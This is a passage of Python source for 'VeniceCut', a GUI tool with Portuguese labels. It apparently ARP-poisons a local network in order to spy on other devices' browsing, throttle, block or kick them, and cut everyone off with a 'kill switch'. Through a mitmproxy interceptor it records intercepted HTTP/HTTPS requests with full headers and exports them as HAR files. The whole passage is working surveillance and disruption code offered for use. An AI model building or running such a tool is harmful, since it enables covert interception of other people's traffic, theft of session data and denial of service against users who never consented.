    def _kick_timer(self, ip):
        time.sleep(KICK_SECONDS)
        with self.lock:
            d = self.devices.get(ip)
            if not d or d.state != "kicked":
                return
            d.state = "limited" if d.limit_kbps else "spy"
        self._restore(ip, d.mac)

    def block_all(self):
        with self.lock:
            ips = [d.ip for d in self.devices.values()]
        for ip in ips:
            self.block(ip)

    def spy_all(self):
        with self.lock:
            ips = [d.ip for d in self.devices.values()]
        for ip in ips:
            self.spy(ip)
        self.add_log(f"Espiando {len(ips)} aparelho(s).")

    def restore_all(self):
        with self.lock:
            alvos = [(d.ip, d.mac) for d in self.devices.values() if d.state != "ok"]
            for d in self.devices.values():
                d.state = "ok"
                d.limit_kbps = 0
        for ip, mac in alvos:
            self.fw_unblock(ip)
            self.shaper.clear(ip)
            self._restore(ip, mac)
        self.add_log(f"Rede restaurada ({len(alvos)}).")

    def black_add(self, dominio):
        dominio = dominio.strip().lower().strip(".")
        if "." not in dominio:
            return False
        self.blacklist.add(dominio)
        self.add_log(f"Dominio bloqueado: {dominio}")
        return True

    def black_del(self, dominio):
        self.blacklist.discard(dominio.strip().lower())

    def start(self):
        threading.Thread(target=self._poison_loop, daemon=True).start()
        threading.Thread(target=self._sniff_loop, daemon=True).start()
        threading.Thread(target=self._forwarder, daemon=True).start()
        threading.Thread(target=self._worker, daemon=True).start()

    def shutdown(self):
        with self.lock:
            alvos = [(d.ip, d.mac) for d in self.devices.values()]
        for ip, mac in alvos:
            try:
                self.fw_unblock(ip)
                self._restore(ip, mac, count=2)
            except Exception:
                pass
        self.shaper.stop()
        if self.modo_forte and self.modo_fwd == "sistema":
            self.fw_forte(False)
        self.stop = True
        # Para o proxy se estiver ativo
        self.stop_proxy()


class App:
    def __init__(self, root, engine, cidr):
        self.root = root
        self.e = engine
        self.cidr = cidr
        self.prev = {}
        self.ultimo_log = 0

        root.title(f"VeniceCut — {engine.my_ip}  |  GW {engine.gw_ip}")
        root.geometry("1220x780")
        root.protocol("WM_DELETE_WINDOW", self.quit)

        top = ttk.Frame(root, padding=6)
        top.pack(fill="x")
        ttk.Label(top, text="VeniceCut", font=("Segoe UI", 15, "bold")).pack(side="left")
        ttk.Label(top, text=f"   rede {cidr}   gateway {engine.gw_ip}",
                  foreground="#555").pack(side="left")

        bar = ttk.Frame(root, padding=(6, 0))
        bar.pack(fill="x")
        ttk.Button(bar, text="Escanear", command=self.scan).pack(side="left", padx=2)
        ttk.Button(bar, text="Selecionar todos", command=self.sel_all).pack(side="left", padx=2)
        ttk.Button(bar, text="Espiar", command=self.do_spy).pack(side="left", padx=2)
        ttk.Button(bar, text="Despioar", command=self.do_despioar).pack(side="left", padx=2)
        ttk.Button(bar, text="Limitar", command=self.do_limit).pack(side="left", padx=2)
        ttk.Button(bar, text="Sem limite", command=self.do_unlimit).pack(side="left", padx=2)
        ttk.Button(bar, text="Bloquear", command=self.do_block).pack(side="left", padx=2)
        ttk.Button(bar, text="Desbloquear", command=self.do_unblock).pack(side="left", padx=2)
        ttk.Button(bar, text="Expulsar", command=self.do_kick).pack(side="left", padx=2)
        ttk.Button(bar, text="Restaurar tudo", command=self.do_restore).pack(side="left", padx=2)
        ttk.Button(bar, text="ESPIAR TUDO", command=self.do_spy_all).pack(side="right", padx=2)
        ttk.Button(bar, text="KILL SWITCH", command=self.do_kill).pack(side="right", padx=2)
        
        # Botão para controle do proxy
        self.proxy_btn = ttk.Button(bar, text="ATIVAR PROXY", command=self.toggle_proxy)
        self.proxy_btn.pack(side="right", padx=2)

        corpo = ttk.Panedwindow(root, orient="horizontal")
        corpo.pack(fill="both", expand=True, padx=6, pady=4)

        esq = ttk.Frame(corpo)
        cols = ("ip", "mac", "vendor", "host", "down", "up", "state")
        self.tree = ttk.Treeview(esq, columns=cols, show="headings",
                                 height=15, selectmode="extended")
        for c, t, w in zip(cols,
                           ("IP", "MAC", "Fabricante", "Host", "↓ kbit/s", "↑ kbit/s", "Estado"),
                           (115, 135, 135, 160, 75, 75, 105)):
            self.tree.heading(c, text=t)
            self.tree.column(c, width=w, anchor="w")
        self.tree.tag_configure("me", background="#b6f0b0", foreground="#04320a")
        self.tree.tag_configure("gw", background="#dbe6f8")
        self.tree.tag_configure("spy", background="#d6ecff")
        self.tree.tag_configure("lim", background="#fff4c9")
        self.tree.tag_configure("blk", background="#ffd4d4")
        self.tree.tag_configure("kick", background="#ffe0b8")
        self.tree.pack(fill="both", expand=True)
        self.tree.bind("<<TreeviewSelect>>", lambda _e: self.show_details())
        corpo.add(esq, weight=3)

        dir_ = ttk.Frame(corpo, width=350)
        corpo.add(dir_, weight=1)
        ttk.Label(dir_, text="Ficha do aparelho", font=("Segoe UI", 11, "bold")).pack(anchor="w")
        self.detalhe = tk.Text(dir_, height=17, width=42, bg="#f7f7f7",
                               font=("Consolas", 9), wrap="word")
        self.detalhe.pack(fill="both", expand=True, pady=4)
        ttk.Button(dir_, text="Identificar aparelho", command=self.do_identify).pack(fill="x", pady=1)
        ttk.Button(dir_, text="Apelido", command=self.do_apelido).pack(fill="x", pady=1)
        ttk.Button(dir_, text="Exportar CSV", command=self.do_export).pack(fill="x", pady=1)

        self.status = tk.StringVar(value="")
        ttk.Label(root, textvariable=self.status, foreground="#036").pack(fill="x", padx=6)

        abas = ttk.Notebook(root)
        abas.pack(fill="both", expand=False, padx=6, pady=(2, 6))

        quadro_sites = ttk.Frame(abas)
        linha_op = ttk.Frame(quadro_sites)
        linha_op.pack(fill="x")
        self.ver_ruido = tk.BooleanVar(value=False)
        ttk.Checkbutton(linha_op, text="mostrar anuncios e telemetria",
                        variable=self.ver_ruido).pack(side="left", padx=4)
        self.auto = tk.BooleanVar(value=True)
        ttk.Checkbutton(linha_op, text="espionar automaticamente",
                        variable=self.auto,
                        command=lambda: setattr(self.e, "auto_spy", self.auto.get())
                        ).pack(side="left", padx=8)
        self.btn_forte = ttk.Button(linha_op, text="MODO FORTE", command=self.do_forte)
        self.btn_forte.pack(side="left", padx=8)
        self.sites = ttk.Treeview(quadro_sites, columns=("h", "ip", "ap", "site"),
                                  show="headings", height=7)
        for c, t, w in zip(("h", "ip", "ap", "site"),
                           ("Hora", "IP", "Aparelho", "URL / dominio"), (80, 115, 170, 560)):
            self.sites.heading(c, text=t)
            self.sites.column(c, width=w, anchor="w")
        self.sites.tag_configure("ruido", foreground="#888")
        self.sites.pack(fill="both", expand=True)
        abas.add(quadro_sites, text="Navegacao")

        quadro_dom = ttk.Frame(abas)
        linha_dom = ttk.Frame(quadro_dom)
        linha_dom.pack(fill="x", pady=3)
        ttk.Label(linha_dom, text="Dominio:").pack(side="left")
        self.dom_entry = ttk.Entry(linha_dom, width=40)
        self.dom_entry.pack(side="left", padx=4)
        ttk.Button(linha_dom, text="Bloquear", command=self.do_black_add).pack(side="left", padx=2)
        ttk.Button(linha_dom, text="Remover", command=self.do_black_del).pack(side="left", padx=2)
        self.dom_list = tk.Listbox(quadro_dom, height=6)
        self.dom_list.pack(fill="both", expand=True)
        abas.add(quadro_dom, text="Dominios bloqueados")

        # Nova aba para requisições do proxy
        if MITMPROXY_AVAILABLE:
            self.proxy_frame = ttk.Frame(abas)
            self.proxy_requests = ttk.Treeview(self.proxy_frame, columns=("hora", "ip", "metodo", "url"),
                                               show="headings", height=10)
            for c, t, w in zip(("hora", "ip", "metodo", "url"),
                               ("Hora", "IP", "Método", "URL"), (80, 115, 80, 600)):
                self.proxy_requests.heading(c, text=t)
                self.proxy_requests.column(c, width=w, anchor="w")
            self.proxy_requests.pack(fill="both", expand=True)
            
            # Botão para exportar requisições
            btn_export_har = ttk.Button(self.proxy_frame, text="Exportar HAR", command=self.export_har)
            btn_export_har.pack(pady=5)
            
            abas.add(self.proxy_frame, text="Requisições Proxy")

        self.scan()
        self.refresh()

    def toggle_proxy(self):
        """Alterna entre ativar e desativar o proxy."""
        if self.e.proxy_active:
            self.e.stop_proxy()
            self.proxy_btn.config(text="ATIVAR PROXY")
        else:
            if self.e.start_proxy():
                self.proxy_btn.config(text="DESATIVAR PROXY")
            else:
                messagebox.showerror("Erro", "Não foi possível iniciar o proxy. Verifique se o mitmproxy está instalado.")

    def export_har(self):
        """Exporta as requisições capturadas como arquivo HAR."""
        if not hasattr(self.e.mitmproxy_master.addons.get('HttpInterceptor'), 'requests'):
            messagebox.showinfo("Exportar HAR", "Nenhuma requisição capturada.")
            return
            
        caminho = filedialog.asksaveasfilename(defaultextension=".har",
                                               filetypes=[("HAR files", "*.har")])
        if not caminho:
            return
            
        # Criar estrutura HAR básica
        har_data = {
            "log": {
                "version": "1.2",
                "creator": {"name": "VeniceCut", "version": "1.0"},
                "entries": []
            }
        }
        
        # Converter requisições para formato HAR
        with self.e.mitmproxy_master.addons.get('HttpInterceptor').lock:
            for req in self.e.mitmproxy_master.addons.get('HttpInterceptor').requests:
                entry = {
                    "startedDateTime": time.strftime("%Y-%m-%dT%H:%M:%S.000Z", time.gmtime(req['timestamp'])),
                    "time": 0,
                    "request": {
                        "method": req['method'],
                        "url": req['url'],
                        "httpVersion": "HTTP/1.1",
                        "headers": [{"name": k, "value": v} for k, v in req['headers'].items()],
                        "queryString": [],
                        "headersSize": -1,
                        "bodySize": req['content_length']
                    },
                    "response": {
                        "status": 0,
                        "statusText": "",
                        "httpVersion": "HTTP/1.1",
                        "headers": [],
                        "cookies": [],
                        "content": {
                            "size": 0,
                            "mimeType": ""
                        },
                        "headersSize": -1,
                        "bodySize": 0,
                        "redirectURL": ""
                    },
                    "cache": {},
                    "timings": {}
                }
                har_data["log"]["entries"].append(entry)
        
        # Salvar arquivo HAR
        import json
        with open(caminho, 'w') as f:
            json.dump(har_data, f, indent=2)
            
        messagebox.showinfo("Exportar HAR", f"Arquivo salvo em {caminho}")

    def sel_ips(self):
        return [i for i in self.tree.selection()
                if i not in (self.e.my_ip, self.e.gw_ip)]

    def sel_all(self):
        self.tree.selection_set([i for i in self.tree.get_children()
                                 if i not in (self.e.my_ip, self.e.gw_ip)])

    def need_sel(self):
        ips = self.sel_ips()
        if not ips:
            messagebox.showinfo("VeniceCut", "Selecione ao menos um aparelho.")
        return ips

    def scan(self):
        threading.Thread(target=self.e.scan, args=(self.cidr,), daemon=True).start()

    def do_spy(self):
        for ip in self.need_sel():
            self.e.spy(ip)

    def do_despioar(self):
        for ip in self.need_sel():
            self.e.despioar(ip)

    def do_spy_all(self):
        threading.Thread(target=self.e.spy_all, daemon=True).start()

    def do_limit(self):
        ips = self.need_sel()
        if not ips:
            return
        kb = simpledialog.askinteger("Limitar", f"Velocidade para {len(ips)} (kbit/s):",
                                     initialvalue=1000, minvalue=32, maxvalue=200000)
        if kb:
            for ip in ips:
                self.e.limit(ip, kb)

    def do_unlimit(self):
        for ip in self.need_sel():
            self.e.unlimit(ip)

    def do_block(self):
        for ip in self.need_sel():
            self.e.block(ip)

    def do_unblock(self):
        for ip in self.need_sel():
            self.e.unblock(ip)

    def do_kick(self):
        for ip in self.need_sel():
            self.e.kick(ip)

    def do_restore(self):
        threading.Thread(target=self.e.restore_all, daemon=True).start()

    def do_kill(self):
        if messagebox.askyesno("KILL SWITCH", "Cortar a internet de TODOS?"):
            threading.Thread(target=self.e.block_all, daemon=True).start()

    def do_forte(self):
        self.e.fw_forte(not self.e.modo_forte)
        self.btn_forte.config(text="DESLIGAR FORTE" if self.e.modo_forte else "MODO FORTE")

    def do_identify(self):
        for ip in self.need_sel():
            self.e.fingerprint(ip)

    def do_apelido(self):
        ips = self.need_sel()
        if not ips:
            return
        ip = ips[0]
        with self.e.lock:
            d = self.e.devices.get(ip)
            atual = d.apelido if d else ""
        nome = simpledialog.askstring("Apelido", f"Nome para {ip}:", initialvalue=atual)
        if nome is not None:
            with self.e.lock:
                d = self.e.devices.get(ip)
                if d:
                    d.apelido = nome.strip()[:40]

    def do_black_add(self):
        texto = self.dom_entry.get()
        if self.e.black_add(texto):
            self.dom_entry.delete(0, "end")
            self.dom_list.insert("end", texto.strip().lower())

    def do_black_del(self):
        sel = self.dom_list.curselection()
        if not sel:
            return
        self.e.black_del(self.dom_list.get(sel[0]))
        self.dom_list.delete(sel[0])

    def do_export(self):
        caminho = filedialog.asksaveasfilename(defaultextension=".csv",
                                               filetypes=[("CSV", "*.csv")])
        if not caminho:
            return
        with self.e.lock:
            dados = list(self.e.devices.values())
        with open(caminho, "w", newline="", encoding="utf-8-sig") as f:
            w = csv.writer(f, delimiter=";")
            w.writerow(["ip", "mac", "fabricante", "modelo", "host", "dhcp",
                        "apelido", "user_agent", "estado", "navegacao"])
            for d in dados:
                w.writerow([d.ip, d.mac, d.vendor, d.modelo, d.hostname,
                            d.dhcp_name, d.apelido, d.ua, d.state,
                            " | ".join(u for _, _, u, r in d.sites[-60:] if not r)])
        messagebox.showinfo("VeniceCut", f"Salvo em {caminho}")

    def _row(self, iid, valores, tags=()):
        if self.tree.exists(iid):
            self.tree.item(iid, values=valores, tags=tags)
        else:
            self.tree.insert("", "end", iid=iid, values=valores, tags=tags)

    def show_details(self):
        ips = self.tree.selection()
        self.detalhe.delete("1.0", "end")
        if not ips:
            return
        ip = ips[0]
        with self.e.lock:
            d = self.e.devices.get(ip)
        if not d:
            self.detalhe.insert("end", f"{ip}\n(este PC ou roteador)")
            return
        self.detalhe.insert("end",
            f"IP        : {d.ip}\nMAC       : {d.mac}\n"
            f"Fabricante: {d.vendor or '-'}\nModelo    : {d.modelo or '-'}\n"
            f"Host      : {d.hostname or '-'}\nNome DHCP : {d.dhcp_name or '-'}\n"
            f"Apelido   : {d.apelido or '-'}\nEstado    : {d.state}\n"
            f"\nUser-Agent:\n{d.ua or '-'}\n\nNavegacao:\n")
        for ts, _, url, ruido in d.sites[-25:]:
            if ruido:
                continue
            self.detalhe.insert("end", f"  {time.strftime('%H:%M', time.localtime(ts))}  {url}\n")

    def refresh(self):
        with self.e.lock:
            dados = list(self.e.devices.values())
            sites = list(self.e.site_log[-120:])
            pkts, total, fwd = self.e.pkts, self.e.bytes, self.e.fwd_pkts
            perdidos = self.e.perdidos
            sniff_ok = self.e.sniff_ok
            tam_log = len(self.e.log)
            forte = self.e.modo_forte
            modo = self.e.modo_fwd
        vistos = set()

        self._row(self.e.my_ip, (self.e.my_ip, self.e.my_mac, "ESTE PC",
                                 "voce esta aqui", "-", "-", "VOCE"), ("me",))
        vistos.add(self.e.my_ip)
        self._row(self.e.gw_ip, (self.e.gw_ip, self.e.gw_mac, "roteador",
                                 "-", "-", "-", "gateway"), ("gw",))
        vistos.add(self.e.gw_ip)

        up_total = down_total = 0
        for d in sorted(dados, key=lambda x: ipaddress.ip_address(x.ip)):
            pu, pd = self.prev.get(d.ip, (d.up, d.down))
            du = max(0, d.up - pu) * 8 / 1000
            dd = max(0, d.down - pd) * 8 / 1000
            self.prev[d.ip] = (d.up, d.down)
            up_total += du
            down_total += dd
            estado = {"ok": "ativo", "spy": "espiando",
                      "limited": f"limitado {d.limit_kbps}k",
                      "blocked": "BLOQUEADO", "cut": "CORTADO",
                      "kicked": "expulso"}[d.state]
            tag = {"ok": (), "spy": ("spy",), "limited": ("lim",),
                   "blocked": ("blk",), "cut": ("blk",), "kicked": ("kick",)}[d.state]
            host = d.apelido or d.hostname or d.dhcp_name or "-"
            self._row(d.ip, (d.ip, d.mac, d.vendor or d.modelo or "-",
                             host, f"{dd:.0f}", f"{du:.0f}", estado), tag)
            vistos.add(d.ip)

        for iid in self.tree.get_children():
            if iid not in vistos:
                self.tree.delete(iid)

        ver = self.ver_ruido.get()
        self.sites.delete(*self.sites.get_children())
        ocultos = 0
        for ts, ip, url, ruido in reversed(sites):
            if ruido and not ver:
                ocultos += 1
                continue
            with self.e.lock:
                d = self.e.devices.get(ip)
                ap = (d.apelido or d.hostname or d.vendor or "") if d else ""
            self.sites.insert("", "end", tags=("ruido",) if ruido else (), values=(
                time.strftime("%H:%M:%S", time.localtime(ts)), ip, ap or "-", url))

        self.status.set(
            f"{len(dados)} aparelho(s) | ↓ {down_total:.0f} kbit/s | "
            f"↑ {up_total:.0f} kbit/s | relay {fwd} pkts (perdidos {perdidos}) | "
            f"captura {'OK' if sniff_ok else 'FALHOU'} | forte {'ON' if forte else 'OFF'} | "
            f"fwd {modo}")
        if tam_log != self.ultimo_log:
            self.ultimo_log = tam_log
            self.logbox.delete("1.0", "end")
            self.logbox.insert("end", "\n".join(self.e.log[-200:]))
            self.logbox.see("end")
        # Atualiza a aba de requisições do proxy se disponível
        if MITMPROXY_AVAILABLE and hasattr(self.e, 'mitmproxy_master'):
            try:
                interceptor = self.e.mitmproxy_master.addons.get('HttpInterceptor')
                if interceptor:
                    self.proxy_requests.delete(*self.proxy_requests.get_children())
                    with interceptor.lock:
                        for req in interceptor.requests[-50:]:  # Mostra apenas as últimas 50 requisições
                            hora = time.strftime("%H:%M:%S", time.localtime(req['timestamp']))
                            self.proxy_requests.insert("", "end", values=(
                                hora, req['client_ip'], req['method'], req['url'][:100]+"..." if len(req['url']) > 100 else req['url']
                            ))
            except Exception as e:
                pass  # Silenciar erros de atualização da interface

    def quit(self):
        self.root.config(cursor="watch")
        self.e.shutdown()
        self.root.destroy()


def local_net(iface, iface_name, my_ip):
    try:
        if IS_LINUX:
            out = run(["ip", "-o", "-4", "addr", "show", "dev", iface_name])
            txt = (out.stdout if out else "") or ""
            m = re.search(r"inet (\d+\.\d+\.\d+\.\d+)/(\d+)", txt)
            if m:
                return ipaddress.ip_network(f"{m.group(1)}/{m.group(2)}", strict=False)
        elif IS_WIN:
            alias = getattr(iface, "description", "") or iface_name
            out = run(["powershell", "-NoProfile", "-Command",
                       f"(Get-NetIPAddress -InterfaceAlias '{alias}' "
                       f"-AddressFamily IPv4).PrefixLength"])
            if out and out.stdout:
                p = re.search(r"\d+", out.stdout)
                if p:
                    return ipaddress.ip_network(f"{my_ip}/{p.group(0)}", strict=False)
    except Exception:
        pass
    return None


def pick_iface(nome):
    for it in conf.ifaces.values():
        alvo = (str(it.name) + " " + str(getattr(it, "description", ""))).lower()
        if nome.lower() in alvo:
            return it
    return None


def arp_cache_lookup(ip):
    out = run(["arp", "-a", ip]) if IS_WIN else run(["ip", "neigh", "show", ip])
    if not out or not out.stdout:
        return None
    m = re.search(r"([0-9a-f]{2}([:-][0-9a-f]{2}){5})", out.stdout, re.I)
    if not m:
        return None
    mac = norm(m.group(1))
    return mac if mac_valido(mac) else None


class HttpInterceptor:
    """Interceptador de requisições HTTP/HTTPS para o mitmproxy."""
    
    def __init__(self, engine):
        self.engine = engine
        self.requests = []
        self.lock = threading.Lock()

    def request(self, flow):
        """Manipula requisições HTTP/HTTPS."""
        with self.lock:
            # Armazena informações da requisição
            req_info = {
                'timestamp': time.time(),
                'client_ip': flow.client_conn.address[0],
                'method': flow.request.method,
                'url': flow.request.url,
                'headers': dict(flow.request.headers),
                'content_length': len(flow.request.content) if flow.request.content else 0
            }
            self.requests.append(req_info)
            # Limita o tamanho da lista de requisições
            if len(self.requests) > 1000:
                self.requests = self.requests[-1000:]
                
        # Adiciona ao log de sites
        client_ip = flow.client_conn.address[0]
        self.engine.add_site(client_ip, flow.request.host, url=flow.request.url)

    def response(self, flow):
        """Manipula respostas HTTP/HTTPS."""
        pass  # Podemos adicionar tratamento de resposta aqui se necessário


def main():
    ap = argparse.ArgumentParser(description="VeniceCut")
    ap.add_argument("-i", "--iface")
    ap.add_argument("-g", "--gateway")
    ap.add_argument("-m", "--mac")
    ap.add_argument("-n", "--net")
    ap.add_argument("--total", type=int, default=200000)
    ap.add_argument("--fwd", choices=["auto", "python", "sistema"], default="auto",
                    help="auto (padrao) tenta o Windows e cai para relay proprio")
    ap.add_argument("--list-ifaces", action="store_true")
    args = ap.parse_args()

    conf.verb = 0
    conf.sniff_promisc = 0

    if args.list_ifaces:
        for it in conf.ifaces.values():
            print(f"{str(it.name):38} {str(getattr(it, 'ip', '-')):16} "
                  f"{str(getattr(it, 'mac', '-')):18} {getattr(it, 'description', '')}")
        return

    if not is_admin():
        sys.exit("Rode como administrador/root.")

    iface, my_ip, gw_ip = conf.route.route("8.8.8.8")
    if args.iface:
        escolhida = pick_iface(args.iface)
        if not escolhida:
            sys.exit(f"Interface '{args.iface}' nao achada.")
        iface = escolhida
        my_ip = getattr(iface, "ip", my_ip)
    iface_name = getattr(iface, "name", str(iface))
    if args.gateway:
        gw_ip = args.gateway
    my_mac = getattr(iface, "mac", None) or get_if_hwaddr(iface)

    print(f"Interface : {getattr(iface, 'description', '') or iface_name}")
    print(f"Seu IP    : {my_ip}   Gateway: {gw_ip}")

    gw_mac = norm(args.mac) if args.mac else resolve_gw_mac(gw_ip, iface)
    if not gw_mac:
        sys.exit("Nao consegui o MAC do roteador. Use -m com o MAC do 'arp -a'.")

    rede = (ipaddress.ip_network(args.net, strict=False) if args.net
            else local_net(iface, iface_name, my_ip)
            or ipaddress.ip_network(f"{my_ip}/24", strict=False))

    engine = Engine(iface, iface_name, my_ip, my_mac, gw_ip, gw_mac,
                    args.total, args.fwd)
    engine.add_log(f"Interface {iface_name} · IP {my_ip} · gateway {gw_ip}")
    engine.add_log("Shaping disponivel." if engine.shaper.start() else "Shaping indisponivel.")
    engine.preparar_forwarding()
    engine.start()

    if tk is None:
        print("Tkinter ausente.")
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            engine.shutdown()
        return

    root = tk.Tk()
    try:
        ttk.Style().theme_use("clam")
    except Exception:
        pass
    App(root, engine, str(rede))
    root.mainloop()


if __name__ == "__main__":
    main()